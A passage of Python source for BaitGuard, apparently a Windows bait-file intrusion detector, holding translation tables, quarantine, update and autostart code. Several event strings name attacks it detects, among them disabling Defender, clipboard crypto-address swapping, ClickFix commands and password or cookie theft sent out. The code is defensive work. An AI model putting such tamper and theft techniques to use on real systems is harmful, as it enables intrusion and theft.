    ("Virensuche wurde ausgeschaltet", "Virus scanning was turned off"),
    ("Manipulationsschutz hat einen Versuch blockiert, Defender abzuschalten", "Tamper protection blocked an attempt to turn off Defender"),
    ("neue Ausnahme - dort sucht Defender nicht mehr nach Viren: ", "new exclusion - Defender no longer scans there: "),
    ("Schutzfunktion abgeschaltet: ", "Protection feature turned off: "),
    ("\n... und ", "\n... and "), (" weitere (siehe Protokoll)", " more (see log)"),
    ("\nNicht verifiziert. Hast du gerade nichts installiert, ist das verdaechtig. Defender prueft die Dateien.",
     "\nNot verified. If you didn't just install something, this is suspicious. Defender is checking the files."),
    ("hat deine kopierte ", "swapped your copied "),
    ("-Adresse gegen eine fremde ausgetauscht (Krypto-Dieb). Zwischenablage geleert - kopiere die Adresse neu und pruefe sie",
     " address for someone else's (crypto thief). Clipboard cleared - copy the address again and check it"),
    ("laeuft nicht - BaitGuard ist blind", "is not running - BaitGuard is blind"),
    ("laeuft nicht mehr - Prozess-Ueberwachung ist blind (Angriff?)", "stopped running - process monitoring is blind (attack?)"),
    ("wurde von aussen geaendert - zurueckgesetzt", "was changed from outside - restored"),
    ("Windows-Ereignisprotokoll-Dienst", "Windows Event Log service"),
    ("war kurz unterbrochen - neu verbunden", "was briefly interrupted - reconnected"),
    ("war geloescht - wieder eingerichtet", "was deleted - set up again"), ("BaitGuard-Autostart", "BaitGuard autostart"),
    ("wurde um ca. ", "was closed unexpectedly at about "),
    (" Uhr unerwartet beendet (abgemeldet? sonst hat es jemand abgeschossen)", " (signed out? otherwise someone killed it)"),
    ("Zielordner ist eine Verknuepfung - nicht wiederhergestellt", "target folder is a link - not restored"),
    ("Ordner des eigenen Koeders gibt es nicht mehr - Koeder aus der Liste genommen",
     "the folder of your own bait no longer exists - bait removed from the list"),
    ("Am Originalort liegt schon eine Datei", "a file already exists at the original location"),
    ("Update-Datei nicht gefunden:", "Update file not found:"), ("Einstellungen nicht gespeichert: ", "Settings not saved: "),
    ("Pruefsumme stimmt nicht - Update abgebrochen", "checksum mismatch - update cancelled"),
    ("unsicherer Pfad im ZIP: ", "unsafe path in ZIP: "), ("BaitGuard.exe fehlt im Update", "BaitGuard.exe missing in update"),
    ("nicht gefunden", "not found"),
    ("nachgemeldet (BaitGuard lief nicht)", "reported late (BaitGuard was not running)"),
    ("nur gewarnt (verifizierte App)", "warned only (verified app)"), ("nur gewarnt (Systemprozess)", "warned only (system process)"),
    ("nur gewarnt (Einstellung)", "warned only (setting)"), ("Explorer neu gestartet (Fremdcode entfernt)", "Explorer restarted (injected code removed)"),
    ("Programm war schon beendet", "program had already exited"),
    (" + Starter eingefroren: ", " + launcher frozen: "), (" + Starter beendet: ", " + launcher killed: "),
    ("Einfrieren fehlgeschlagen", "freeze failed"), ("EINGEFROREN", "FROZEN"), ("Internet gesperrt", "internet blocked"),
    ("BEENDET", "KILLED"), ("Manipulation", "Tampering"),
    ("verschoben/umbenannt/geloescht", "moved/renamed/deleted"), ("Rechte/Besitzer geaendert", "permissions/owner changed"),
    ("veraendert/ueberschrieben", "modified/overwritten"), ("BLOCKIERT, nichts gestohlen", "BLOCKED, nothing stolen"),
    ("gelesen", "read"), ("versucht BaitGuard zu beenden/anzuhalten/zu manipulieren", "tries to kill/suspend/tamper with BaitGuard"),
    ("Verdaechtiger Befehl aus Ausfuehren-Dialog/Explorer (ClickFix?)", "Suspicious command from Run dialog/Explorer (ClickFix?)"),
    ("liest echte Passwoerter/Cookies von", "reads real passwords/cookies of"),
    ("PowerShell-Skript stiehlt Passwoerter/Cookies und sendet sie ins Internet", "PowerShell script steals passwords/cookies and sends them out"),
    ("stiehlt Passwoerter/Cookies und sendet sie ins Internet", "steals passwords/cookies and sends them out"),
    ("veraendert/loescht viele Dateien in kurzer Zeit", "changes/deletes many files in a short time"),
    ("Ransomware?", "ransomware?"), ("wurde von aussen wieder aufgetaut - sofort beendet", "was resumed from outside - killed at once"),
    ("von Defender als Schadsoftware bestaetigt - beendet und in Quarantaene", "confirmed as malware by Defender - killed and quarantined"),
    ("neu eingetragen (startet bei jedem PC-Start)", "newly added (starts with every boot)"),
    ("hat Schadsoftware gefunden und entfernt - Details in Windows-Sicherheit > Schutzverlauf",
     "found and removed malware - details in Windows Security > Protection history"),
    ("fertig - nichts gefunden", "done - nothing found"), ("laeuft (dauert einige Minuten) ...", "running (takes a few minutes) ..."),
    ("nicht moeglich (Defender fehlt oder ist aus)", "not possible (Defender missing or off)"),
    ("wurde geaendert (evtl. abgeschaltet)", "was changed (maybe turned off)"),
    ("wurde geloescht - jemand verwischt Spuren", "was cleared - someone is covering tracks"),
    ("Koeder fehlte (verschoben/geloescht) - neu ausgelegt", "bait was missing (moved/deleted) - planted again"),
    ("harmlose Zugriffe geprueft", "harmless accesses checked"), ("Treffer in 7 Tagen", "hits in 7 days"),
    ("alles ruhig", "all quiet"), ("Details im Protokoll", "details in the log"), ("Wochenbericht", "Weekly summary"),
    ("Windows-Dateiueberwachung", "Windows file auditing"), ("Windows-Sicherheitsprotokoll", "Windows security log"),
    ("Zwischenablage", "Clipboard"), ("Defender-Schnellscan", "Defender quick scan"), ("Defender-Vollscan", "Defender full scan"),
    ("in Quarantaene", "quarantined"), ("Quarantaene", "quarantine"),
    ("PowerShell-Skript", "PowerShell script"), ("Ueberwachung", "Monitoring"),
]


# Haeufige Ereignistexte in weiteren Sprachen (gleiche Reihenfolge wie EVENT_KEYS).
# Alles, was hier fehlt, erscheint auf Englisch.
EVENT_KEYS = (
    "nachgemeldet (BaitGuard lief nicht)", "nur gewarnt (verifizierte App)", "nur gewarnt (Systemprozess)",
    "nur gewarnt (Einstellung)", "Explorer neu gestartet (Fremdcode entfernt)", "Einfrieren fehlgeschlagen",
    "EINGEFROREN", "Internet gesperrt", "BEENDET", "Manipulation", "verschoben/umbenannt/geloescht",
    "Rechte/Besitzer geaendert", "veraendert/ueberschrieben", "BLOCKIERT, nichts gestohlen", "gelesen",
    "versucht BaitGuard zu beenden/anzuhalten/zu manipulieren", "veraendert/loescht viele Dateien in kurzer Zeit",
    "neu eingetragen (startet bei jedem PC-Start)", "fertig - nichts gefunden", "laeuft (dauert einige Minuten) ...",
    "harmlose Zugriffe geprueft", "Treffer in 7 Tagen", "alles ruhig", "Details im Protokoll", "Wochenbericht",
    "Zwischenablage", "Defender-Schnellscan", "Defender-Vollscan", "in Quarantaene", "Quarantaene")
EVENT_TEXT = {lang: dict(zip(EVENT_KEYS, texts, strict=True)) for lang, texts in {
    "es": ("notificado tarde (BaitGuard no estaba activo)", "solo aviso (app verificada)", "solo aviso (proceso del sistema)",
           "solo aviso (ajuste)", "Explorer reiniciado (código ajeno eliminado)", "error al congelar",
           "CONGELADO", "Internet bloqueado", "FINALIZADO", "Manipulación", "movido/renombrado/eliminado",
           "permisos/propietario cambiados", "modificado/sobrescrito", "BLOQUEADO, nada robado", "leído",
           "intenta cerrar/pausar/manipular BaitGuard", "cambia/borra muchos archivos en poco tiempo",
           "añadido (se inicia con cada arranque)", "terminado - nada encontrado", "en curso (tarda unos minutos) ...",
           "accesos inofensivos revisados", "detecciones en 7 días", "todo tranquilo", "detalles en el registro", "Resumen semanal",
           "Portapapeles", "Análisis rápido de Defender", "Análisis completo de Defender", "en cuarentena", "cuarentena"),
    "fr": ("signalé en retard (BaitGuard ne tournait pas)", "simple avertissement (app vérifiée)",
           "simple avertissement (processus système)", "simple avertissement (réglage)",
           "Explorer redémarré (code étranger supprimé)", "échec du gel",
           "GELÉ", "Internet bloqué", "ARRÊTÉ", "Manipulation", "déplacé/renommé/supprimé",
           "droits/propriétaire modifiés", "modifié/écrasé", "BLOQUÉ, rien volé", "lu",
           "tente d'arrêter/suspendre/manipuler BaitGuard", "modifie/supprime beaucoup de fichiers en peu de temps",
           "nouvelle entrée (démarre à chaque démarrage du PC)", "terminé - rien trouvé", "en cours (quelques minutes) ...",
           "accès inoffensifs vérifiés", "alertes en 7 jours", "tout est calme", "détails dans le journal", "Résumé hebdomadaire",
           "Presse-papiers", "Analyse rapide Defender", "Analyse complète Defender", "en quarantaine", "quarantaine"),
    "it": ("segnalato in ritardo (BaitGuard non era attivo)", "solo avviso (app verificata)", "solo avviso (processo di sistema)",
           "solo avviso (impostazione)", "Explorer riavviato (codice estraneo rimosso)", "congelamento non riuscito",
           "CONGELATO", "Internet bloccato", "TERMINATO", "Manomissione", "spostato/rinominato/eliminato",
           "permessi/proprietario cambiati", "modificato/sovrascritto", "BLOCCATO, niente rubato", "letto",
           "tenta di chiudere/sospendere/manomettere BaitGuard", "modifica/elimina molti file in poco tempo",
           "nuova voce (parte a ogni avvio del PC)", "finito - niente trovato", "in corso (richiede qualche minuto) ...",
           "accessi innocui controllati", "rilevamenti in 7 giorni", "tutto tranquillo", "dettagli nel registro",
           "Riepilogo settimanale", "Appunti", "Scansione rapida Defender", "Scansione completa Defender",
           "in quarantena", "quarantena"),
    "nl": ("later gemeld (BaitGuard draaide niet)", "alleen gewaarschuwd (geverifieerde app)",
           "alleen gewaarschuwd (systeemproces)", "alleen gewaarschuwd (instelling)",
           "Verkenner opnieuw gestart (vreemde code verwijderd)", "bevriezen mislukt",
           "BEVROREN", "internet geblokkeerd", "BEËINDIGD", "Manipulatie", "verplaatst/hernoemd/verwijderd",
           "rechten/eigenaar gewijzigd", "gewijzigd/overschreven", "GEBLOKKEERD, niets gestolen", "gelezen",
           "probeert BaitGuard te beëindigen/pauzeren/manipuleren", "wijzigt/verwijdert veel bestanden in korte tijd",
           "nieuw toegevoegd (start bij elke pc-start)", "klaar - niets gevonden", "bezig (duurt een paar minuten) ...",
           "onschuldige toegangen gecontroleerd", "detecties in 7 dagen", "alles rustig", "details in het logboek",
           "Weekoverzicht", "Klembord", "Defender snelle scan", "Defender volledige scan", "in quarantaine", "quarantaine"),
    "pt": ("notificado depois (BaitGuard não estava rodando)", "apenas aviso (app verificado)", "apenas aviso (processo do sistema)",
           "apenas aviso (configuração)", "Explorer reiniciado (código estranho removido)", "falha ao congelar",
           "CONGELADO", "Internet bloqueada", "ENCERRADO", "Adulteração", "movido/renomeado/excluído",
           "permissões/proprietário alterados", "alterado/sobrescrito", "BLOQUEADO, nada roubado", "lido",
           "tenta encerrar/pausar/adulterar o BaitGuard", "altera/exclui muitos arquivos em pouco tempo",
           "nova entrada (inicia com o PC)", "concluído - nada encontrado", "em andamento (leva alguns minutos) ...",
           "acessos inofensivos verificados", "detecções em 7 dias", "tudo tranquilo", "detalhes no log", "Resumo semanal",
           "Área de transferência", "Verificação rápida do Defender", "Verificação completa do Defender",
           "em quarentena", "quarentena"),
    "pl": ("zgłoszone później (BaitGuard nie działał)", "tylko ostrzeżenie (zweryfikowana aplikacja)",
           "tylko ostrzeżenie (proces systemowy)", "tylko ostrzeżenie (ustawienie)",
           "Eksplorator uruchomiony ponownie (obcy kod usunięty)", "zamrożenie nie powiodło się",
           "ZAMROŻONO", "Internet zablokowany", "ZAKOŃCZONO", "Manipulacja", "przeniesiono/zmieniono nazwę/usunięto",
           "zmieniono uprawnienia/właściciela", "zmieniono/nadpisano", "ZABLOKOWANO, nic nie skradziono", "odczytano",
           "próbuje zamknąć/wstrzymać/zmanipulować BaitGuard", "zmienia/usuwa wiele plików w krótkim czasie",
           "nowy wpis (uruchamia się przy każdym starcie PC)", "gotowe - nic nie znaleziono", "trwa (potrwa kilka minut) ...",
           "sprawdzone nieszkodliwe dostępy", "wykryć w ciągu 7 dni", "wszystko spokojnie", "szczegóły w dzienniku",
           "Raport tygodniowy", "Schowek", "Szybkie skanowanie Defender", "Pełne skanowanie Defender",
           "w kwarantannie", "kwarantanna"),
    "tr": ("geç bildirildi (BaitGuard çalışmıyordu)", "yalnızca uyarı (doğrulanmış uygulama)", "yalnızca uyarı (sistem işlemi)",
           "yalnızca uyarı (ayar)", "Explorer yeniden başlatıldı (yabancı kod kaldırıldı)", "dondurma başarısız",
           "DONDURULDU", "İnternet engellendi", "SONLANDIRILDI", "Kurcalama", "taşındı/yeniden adlandırıldı/silindi",
           "izinler/sahip değiştirildi", "değiştirildi/üzerine yazıldı", "ENGELLENDİ, hiçbir şey çalınmadı", "okundu",
           "BaitGuard'ı kapatmaya/durdurmaya/kurcalamaya çalışıyor", "kısa sürede çok sayıda dosyayı değiştiriyor/siliyor",
           "yeni eklendi (her açılışta başlar)", "bitti - hiçbir şey bulunamadı", "çalışıyor (birkaç dakika sürer) ...",
           "zararsız erişim kontrol edildi", "tespit (7 gün)", "her şey sakin", "ayrıntılar günlükte", "Haftalık özet",
           "Pano", "Defender hızlı tarama", "Defender tam tarama", "karantinada", "karantina"),
    "ru": ("сообщено позже (BaitGuard не работал)", "только предупреждение (проверенное приложение)",
           "только предупреждение (системный процесс)", "только предупреждение (настройка)",
           "Проводник перезапущен (чужой код удалён)", "не удалось заморозить",
           "ЗАМОРОЖЕНО", "интернет заблокирован", "ЗАВЕРШЕНО", "Вмешательство", "перемещено/переименовано/удалено",
           "изменены права/владелец", "изменено/перезаписано", "ЗАБЛОКИРОВАНО, ничего не украдено", "прочитано",
           "пытается завершить/приостановить/изменить BaitGuard", "изменяет/удаляет много файлов за короткое время",
           "добавлено (запускается при каждом старте ПК)", "готово - ничего не найдено", "выполняется (займёт несколько минут) ...",
           "безопасных обращений проверено", "срабатываний за 7 дней", "всё спокойно", "подробности в журнале",
           "Недельный отчёт", "Буфер обмена", "Быстрая проверка Defender", "Полная проверка Defender",
           "в карантине", "карантин"),
}.items()}


ACCESS_I18N = {}  # Zugriffs-Saetze je Sprache (gleiche Reihenfolge wie die ersten 8 Eintraege von EN)
for _lang, _texts in {
    "es": ("intentó leer el archivo – Windows lo bloqueó, no se robó nada",
           "intentó modificar el archivo – Windows lo bloqueó, el archivo no ha cambiado",
           "intentó renombrar, mover o eliminar el archivo – Windows lo bloqueó, el archivo no ha cambiado",
           "intentó cambiar los permisos del archivo – Windows lo bloqueó",
           "renombró, movió o eliminó el archivo", "cambió los permisos del archivo", "leyó el archivo", "modificó el archivo"),
    "fr": ("a tenté de lire le fichier – Windows l'a bloqué, rien n'a été volé",
           "a tenté de modifier le fichier – Windows l'a bloqué, le fichier est intact",
           "a tenté de renommer, déplacer ou supprimer le fichier – Windows l'a bloqué, le fichier est intact",
           "a tenté de modifier les droits du fichier – Windows l'a bloqué",
           "a renommé, déplacé ou supprimé le fichier", "a modifié les droits du fichier", "a lu le fichier",
           "a modifié le fichier"),
    "it": ("ha tentato di leggere il file – Windows l'ha bloccato, niente è stato rubato",
           "ha tentato di modificare il file – Windows l'ha bloccato, il file è invariato",
           "ha tentato di rinominare, spostare o eliminare il file – Windows l'ha bloccato, il file è invariato",
           "ha tentato di cambiare i permessi del file – Windows l'ha bloccato",
           "ha rinominato, spostato o eliminato il file", "ha cambiato i permessi del file", "ha letto il file",
           "ha modificato il file"),
    "nl": ("probeerde het bestand te lezen – Windows heeft het geblokkeerd, er is niets gestolen",
           "probeerde het bestand te wijzigen – Windows heeft het geblokkeerd, het bestand is ongewijzigd",
           "probeerde het bestand te hernoemen, verplaatsen of verwijderen – Windows heeft het geblokkeerd, het bestand is ongewijzigd",
           "probeerde de rechten van het bestand te wijzigen – Windows heeft het geblokkeerd",
           "heeft het bestand hernoemd, verplaatst of verwijderd", "heeft de rechten van het bestand gewijzigd",
           "heeft het bestand gelezen", "heeft het bestand gewijzigd"),
    "pt": ("tentou ler o arquivo – o Windows bloqueou, nada foi roubado",
           "tentou alterar o arquivo – o Windows bloqueou, o arquivo não foi alterado",
           "tentou renomear, mover ou excluir o arquivo – o Windows bloqueou, o arquivo não foi alterado",
           "tentou alterar as permissões do arquivo – o Windows bloqueou",
           "renomeou, moveu ou excluiu o arquivo", "alterou as permissões do arquivo", "leu o arquivo", "alterou o arquivo"),
    "pl": ("próbował odczytać plik – Windows to zablokował, nic nie skradziono",
           "próbował zmienić plik – Windows to zablokował, plik jest bez zmian",
           "próbował zmienić nazwę, przenieść lub usunąć plik – Windows to zablokował, plik jest bez zmian",
           "próbował zmienić uprawnienia pliku – Windows to zablokował",
           "zmienił nazwę, przeniósł lub usunął plik", "zmienił uprawnienia pliku", "odczytał plik", "zmienił plik"),
    "tr": ("dosyayı okumaya çalıştı – Windows engelledi, hiçbir şey çalınmadı",
           "dosyayı değiştirmeye çalıştı – Windows engelledi, dosya değişmedi",
           "dosyayı yeniden adlandırmaya, taşımaya veya silmeye çalıştı – Windows engelledi, dosya değişmedi",
           "dosyanın izinlerini değiştirmeye çalıştı – Windows engelledi",
           "dosyayı yeniden adlandırdı, taşıdı veya sildi", "dosyanın izinlerini değiştirdi", "dosyayı okudu",
           "dosyayı değiştirdi"),
    "ru": ("пытался прочитать файл – Windows заблокировал, ничего не украдено",
           "пытался изменить файл – Windows заблокировал, файл не изменён",
           "пытался переименовать, переместить или удалить файл – Windows заблокировал, файл не изменён",
           "пытался изменить права доступа к файлу – Windows заблокировал",
           "переименовал, переместил или удалил файл", "изменил права доступа к файлу", "прочитал файл", "изменил файл"),
}.items():
    ACCESS_I18N[_lang] = dict(zip([de for de, _ in EN[:8]], _texts, strict=True))


def translate(text, lang):
    """Deutschen Ereignistext in lang ausgeben; was in der Sprache fehlt, kommt englisch."""
    if lang == "de":
        return text
    own = {**EVENT_TEXT.get(lang, {}), **ACCESS_I18N.get(lang, {})}
    for de, en in EN:  # Reihenfolge von EN bleibt: lange Saetze vor ihren Teilstuecken
        text = text.replace(de, own.get(de, en))
    return text


def to_en(text):
    """Bekannte deutsche Ereignistexte uebersetzen; Unbekanntes bleibt deutsch."""
    return translate(text, "en")


def file_sha256(path):
    st = os.stat(path)
    key = (os.path.normcase(path), st.st_size, st.st_mtime_ns)
    if key not in _HASHES:
        h = hashlib.sha256()
        with open(path, "rb") as f:
            for chunk in iter(lambda: f.read(1 << 20), b""):
                h.update(chunk)
        if len(_HASHES) > 500:
            _HASHES.clear()
        _HASHES[key] = h.hexdigest()
    return _HASHES[key]


def is_allowed(path, allowed=None):
    """Vom Benutzer immer erlaubt? Gilt nur fuer genau diese Datei: ausgetauscht/aktualisiert -> wieder Warnung."""
    allowed = load_json(ALLOWED, []) if allowed is None else allowed
    if not path or not isinstance(allowed, list):
        return False
    norm = os.path.normcase(path)
    hashes = {a.get("sha256") for a in allowed if isinstance(a, dict) and os.path.normcase(str(a.get("path", ""))) == norm}
    if not hashes:
        return False
    try:
        return file_sha256(path) in hashes
    except OSError:
        return False


def allow_program(path):
    allowed = [a for a in load_json(ALLOWED, []) if isinstance(a, dict)
               and os.path.normcase(str(a.get("path", ""))) != os.path.normcase(path)]
    allowed.append({"path": path, "sha256": file_sha256(path)})
    save_json(ALLOWED, allowed)


def unallow_program(path):
    save_json(ALLOWED, [a for a in load_json(ALLOWED, []) if isinstance(a, dict) and a.get("path") != path])


def quarantine_ok(path):
    """Nur Programme aus Benutzerordnern: nie Windows, Program Files oder Skript-Programme (dein Python!)."""
    p = (path or "").lower()
    return (bool(p) and os.path.isfile(path) and not in_system_dir(p) and not p.startswith(ADMIN_PREFIXES)
            and os.path.basename(p) not in SCRIPT_HOSTS and p != OWN_EXE)


@contextlib.contextmanager
def pinned(path, is_dir=False):
    """Oeffnet Datei/Ordner und haelt das Handle offen: solange kann niemand einen Elternordner umbenennen oder
    gegen eine Junction tauschen (Windows verweigert das). Liefert den echten Ort (Junctions aufgeloest) zum Pruefen.
    Ohne das koennte Malware zwischen Pruefung und Verschieben den Ordner umlenken und BaitGuard (Admin) z. B.
    die eigene BaitGuard.exe in Program Files "in Quarantaene" schieben."""
    k32 = ctypes.WinDLL("kernel32", use_last_error=True)
    k32.CreateFileW.restype = ctypes.c_void_p
    k32.CreateFileW.argtypes = [ctypes.c_wchar_p, ctypes.c_ulong, ctypes.c_ulong, ctypes.c_void_p,
                                ctypes.c_ulong, ctypes.c_ulong, ctypes.c_void_p]
    k32.GetFinalPathNameByHandleW.argtypes = [ctypes.c_void_p, ctypes.c_wchar_p, ctypes.c_ulong, ctypes.c_ulong]
    k32.CloseHandle.argtypes = [ctypes.c_void_p]
    # Attribute lesen + SYNCHRONIZE; alle Freigaben (auch Loeschen: unser eigenes Verschieben); Reparse-Punkt nicht folgen
    h = k32.CreateFileW(path, 0x80 | 0x00100000, 7, None, 3, 0x00200000 | (0x02000000 if is_dir else 0), None)
    if h is None or h == ctypes.c_void_p(-1).value:
        raise ctypes.WinError(ctypes.get_last_error())
    try:
        buf = ctypes.create_unicode_buffer(32768)
        n = k32.GetFinalPathNameByHandleW(h, buf, 32768, 0)
        real = buf.value[:n] if 0 < n < 32768 else ""
        if real.startswith("\\\\?\\UNC\\"):
            real = "\\\\" + real[8:]
        elif real.startswith("\\\\?\\"):
            real = real[4:]
        yield real
    finally:
        k32.CloseHandle(h)


def same_path(a, b):
    return bool(a) and os.path.normcase(os.path.abspath(a)) == os.path.normcase(os.path.abspath(b))


def quarantine_file(path):
    """Beendetes Programm in den gesperrten Ordner verschieben. Rueckgabe: neuer Pfad oder None."""
    if not SETTINGS["quarantine"] or not quarantine_ok(path):
        return None
    os.makedirs(QUARANTINE_DIR, exist_ok=True)
    for _ in range(10):  # der beendete Prozess gibt die Datei erst nach einem Moment frei
        try:
            with pinned(path) as real:
                if not same_path(real, path) or is_reparse(real) or not quarantine_ok(real):
                    log(f"Quarantaene abgelehnt: {path} liegt in Wirklichkeit unter {real} (Junction?)")
                    return None
                digest = file_sha256(real)
                dest = os.path.join(QUARANTINE_DIR, digest + ".quarantine")
                shutil.move(real, dest)
            break
        except OSError:
            time.sleep(0.5)
    else:
        return None
    items = [q for q in load_json(QUARANTINE, []) if isinstance(q, dict) and q.get("id") != digest]
    items.append({"id": digest, "path": path, "time": datetime.datetime.now().isoformat(timespec="seconds")})
    save_json(QUARANTINE, items)
    log(f"In Quarantaene: {path}")
    return dest


def _quarantine_item(qid):
    if not isinstance(qid, str) or not re.fullmatch(r"[0-9a-f]{64}", qid):
        return None
    return next((q for q in load_json(QUARANTINE, []) if isinstance(q, dict) and q.get("id") == qid), None)


def restore_file(qid):
    item = _quarantine_item(qid)
    if not item:
        return "nicht gefunden"
    dst = item["path"]
    d = os.path.dirname(dst)
    while d and os.path.dirname(d) != d:  # Junction koennte das Zurueckschreiben nach C:\Windows umlenken
        if is_reparse(d):
            return "Zielordner ist eine Verknuepfung - nicht wiederhergestellt"
        d = os.path.dirname(d)
    if os.path.exists(dst):
        return "Am Originalort liegt schon eine Datei"
    os.makedirs(os.path.dirname(dst), exist_ok=True)
    with pinned(os.path.dirname(dst), True) as real:  # Zielordner festhalten: kein Umlenken zwischen Pruefen und Schreiben
        if not same_path(real, os.path.dirname(dst)):
            return "Zielordner ist eine Verknuepfung - nicht wiederhergestellt"
        if os.path.exists(dst):
            return "Am Originalort liegt schon eine Datei"
        shutil.move(os.path.join(QUARANTINE_DIR, qid + ".quarantine"), dst)
    save_json(QUARANTINE, [q for q in load_json(QUARANTINE, []) if isinstance(q, dict) and q.get("id") != qid])
    log(f"Aus Quarantaene wiederhergestellt: {dst}")
    return ""


def delete_quarantined(qid):
    if not _quarantine_item(qid):
        return "nicht gefunden"
    f = os.path.join(QUARANTINE_DIR, qid + ".quarantine")
    if os.path.exists(f):
        os.remove(f)
    save_json(QUARANTINE, [q for q in load_json(QUARANTINE, []) if isinstance(q, dict) and q.get("id") != qid])
    log(f"Aus Quarantaene geloescht: {qid}")
    return ""


def latest_release():
    """(Tag, ZIP-URL, SHA256-URL) der neuesten GitHub-Version."""
    import urllib.request
    req = urllib.request.Request(f"https://api.github.com/repos/{GITHUB_REPO}/releases/latest",
                                 headers={"User-Agent": "BaitGuard", "Accept": "application/vnd.github+json"})
    with urllib.request.urlopen(req, timeout=15) as r:
        data = json.load(r)
    prefix = f"https://github.com/{GITHUB_REPO}/releases/download/"
    urls = {a.get("name", ""): a.get("browser_download_url", "") for a in data.get("assets", [])}
    zip_name = next((n for n in urls if n.endswith("-windows.zip") and urls[n].startswith(prefix)), None)
    sha = urls.get(f"{zip_name}.sha256", "") if zip_name else ""
    return data.get("tag_name", ""), urls.get(zip_name), sha if sha.startswith(prefix) else None


def install_update(zip_url, sha_url):
    """ZIP laden, Pruefsumme vergleichen, entpacken, Hilfsskript ersetzt Program Files und startet neu."""
    import urllib.request, zipfile
    work = os.path.join(APP_DIR, "update")
    shutil.rmtree(work, ignore_errors=True)
    os.makedirs(work)
    z = os.path.join(work, "new.zip")
    urllib.request.urlretrieve(zip_url, z)
    with urllib.request.urlopen(sha_url, timeout=15) as r:
        want = r.read().decode().split()[0].lower()
    if file_sha256(z) != want:
        raise ValueError("Pruefsumme stimmt nicht - Update abgebrochen")
    with zipfile.ZipFile(z) as f:
        for name in f.namelist():  # keine Pfade ausserhalb des Update-Ordners (../)
            if name.startswith(("/", "\\")) or ".." in name.replace("\\", "/").split("/"):
                raise ValueError(f"unsicherer Pfad im ZIP: {name}")
        f.extractall(work)
    new = os.path.join(work, "BaitGuard")
    if not os.path.isfile(os.path.join(new, "BaitGuard.exe")):
        raise ValueError("BaitGuard.exe fehlt im Update")
    # Die neue Version ersetzt sich selbst (eigenes Fenster, kein CMD). Sie laeuft aus dem admin-geschuetzten
    # Update-Ordner und erbt die Admin-Rechte; run_updater() prueft den Ordner noch einmal.
    exe = os.path.join(new, "BaitGuard.exe")
    flags = subprocess.CREATE_NEW_PROCESS_GROUP
    try:
        subprocess.Popen([exe, "--updater"], cwd=new, creationflags=flags | 0x01000000)  # BREAKAWAY_FROM_JOB
    except OSError:
        subprocess.Popen([exe, "--updater"], cwd=new, creationflags=flags)


def load_settings(data=None):
    """settings.json -> SETTINGS. Unbekannte Schluessel oder falsche Werte: Standard behalten."""
    data = load_json(SETTINGS_FILE, {}) if data is None else data
    SETTINGS.clear()
    SETTINGS.update(DEFAULT_SETTINGS)
    if isinstance(data, dict):
        SETTINGS.update({k: v for k, v in data.items()
                         if k in DEFAULT_SETTINGS and type(v) is type(DEFAULT_SETTINGS[k])})
    if SETTINGS["reaction"] not in REACTIONS:
        SETTINGS["reaction"] = "freeze"
    if SETTINGS["full_scan_days"] not in SCAN_DAYS:
        SETTINGS["full_scan_days"] = 30
    if SETTINGS["language"] not in LANGS:
        SETTINGS["language"] = "auto"


def uninstall_baits():
    STOPPING.set()
    with GUARD_LOCK:  # eine laufende Selbstpruefung erst fertig werden lassen (sie wuerde neu auslegen)
        try:
            set_autostart(False)
        except Exception as e:
            log(f"Autostart entfernen fehlgeschlagen: {e}")
        enable_security_privilege()
        for s in load_state():
            try:
                remove_bait(s["path"], s.get("root"))
            except OSError as e:
                log(f"Konnte {s['path']} nicht entfernen: {e}")
        for path in load_json(STORES, []):
            try:
                unaudit_store(path)
            except Exception as e:
                log(f"Ueberwachung von {path} nicht entfernt: {e!r}")
        unblock_internet()  # Firewall-Sperren nicht verwaist zuruecklassen
        try:
            set_audit(False)
        except Exception as e:
            log(f"auditpol zuruecksetzen fehlgeschlagen: {e}")
        shutil.rmtree(APP_DIR, ignore_errors=True)
    if getattr(sys, "frozen", False):  # laufende .exe kann sich nicht selbst loeschen: kurz danach
        subprocess.Popen(f'"{sysexe("cmd.exe")}" /d /c ping -n 4 127.0.0.1 >nul & rmdir /s /q "{PROGRAM_DIR}"',
                         creationflags=subprocess.CREATE_NO_WINDOW)


def set_autostart(enable):
    """Geplante Aufgabe: bei jeder Anmeldung mit Admin-Rechten starten, ohne UAC-Abfrage.
    Zweiter Ausloeser jede Minute = Waechter: wird BaitGuard beendet, laeuft es kurz danach wieder."""
    if enable:
        if getattr(sys, "frozen", False):
            action = f"New-ScheduledTaskAction -Execute '{os.path.join(PROGRAM_DIR, 'BaitGuard.exe')}'"
        else:  # Entwicklungsmodus: Skript direkt (unsicherer, Dateien liegen im Benutzerordner)
            pythonw = os.path.join(os.path.dirname(sys.executable), "pythonw.exe")
            action = (f"New-ScheduledTaskAction -Execute '{pythonw}' "
                      f"-Argument '\"{os.path.abspath(__file__)}\"'")
        import win32api
        user = win32api.GetUserNameEx(2).replace("'", "''")  # aus dem Anmelde-Token, nicht aus %USERNAME% (HKCU)
        ps = (f"$a={action};"
              f"$u='{user}';"
              "$t1=New-ScheduledTaskTrigger -AtLogOn -User $u;"
              "$t2=New-ScheduledTaskTrigger -Once -At (Get-Date) -RepetitionInterval (New-TimeSpan -Minutes 1);"
              "$p=New-ScheduledTaskPrincipal -UserId $u -RunLevel Highest -LogonType Interactive;"
              # ohne diese Settings beendet Windows die Aufgabe nach 72 h bzw. im Akkubetrieb
              "$s=New-ScheduledTaskSettingsSet -ExecutionTimeLimit 0 -AllowStartIfOnBatteries "
              "-DontStopIfGoingOnBatteries -MultipleInstances IgnoreNew -RestartCount 999 "
              "-RestartInterval (New-TimeSpan -Minutes 1);"
              "Register-ScheduledTask -TaskName BaitGuard -Action $a -Trigger @($t1,$t2) -Principal $p "
              "-Settings $s -Force | Out-Null")
    else:
        ps = "Unregister-ScheduledTask -TaskName BaitGuard -Confirm:$false -ErrorAction SilentlyContinue"
    # Zeitgrenze: haengt WMI (Aufgabenplanung laeuft darueber), darf der Start nicht ewig blockieren
    powershell(ps, ("Microsoft.PowerShell.Utility", "ScheduledTasks"), check=True, capture_output=True,
               creationflags=subprocess.CREATE_NO_WINDOW, timeout=60)


def utc_stamp(dt):
    return dt.strftime("%Y-%m-%dT%H:%M:%S.000Z")


SEEN_LOCK = threading.Lock()
SEEN_MAX = [None]


def mark_seen(dt):
    """Bis hierhin ist alles gemeldet: beim naechsten Start nichts davon nachmelden."""
    with SEEN_LOCK:
        if SEEN_MAX[0] is not None and dt <= SEEN_MAX[0]:
            return
        SEEN_MAX[0] = dt
        with open(LAST_SEEN, "w") as f:
            f.write(dt.strftime("%Y-%m-%dT%H:%M:%S.%fZ"))


class Watcher:
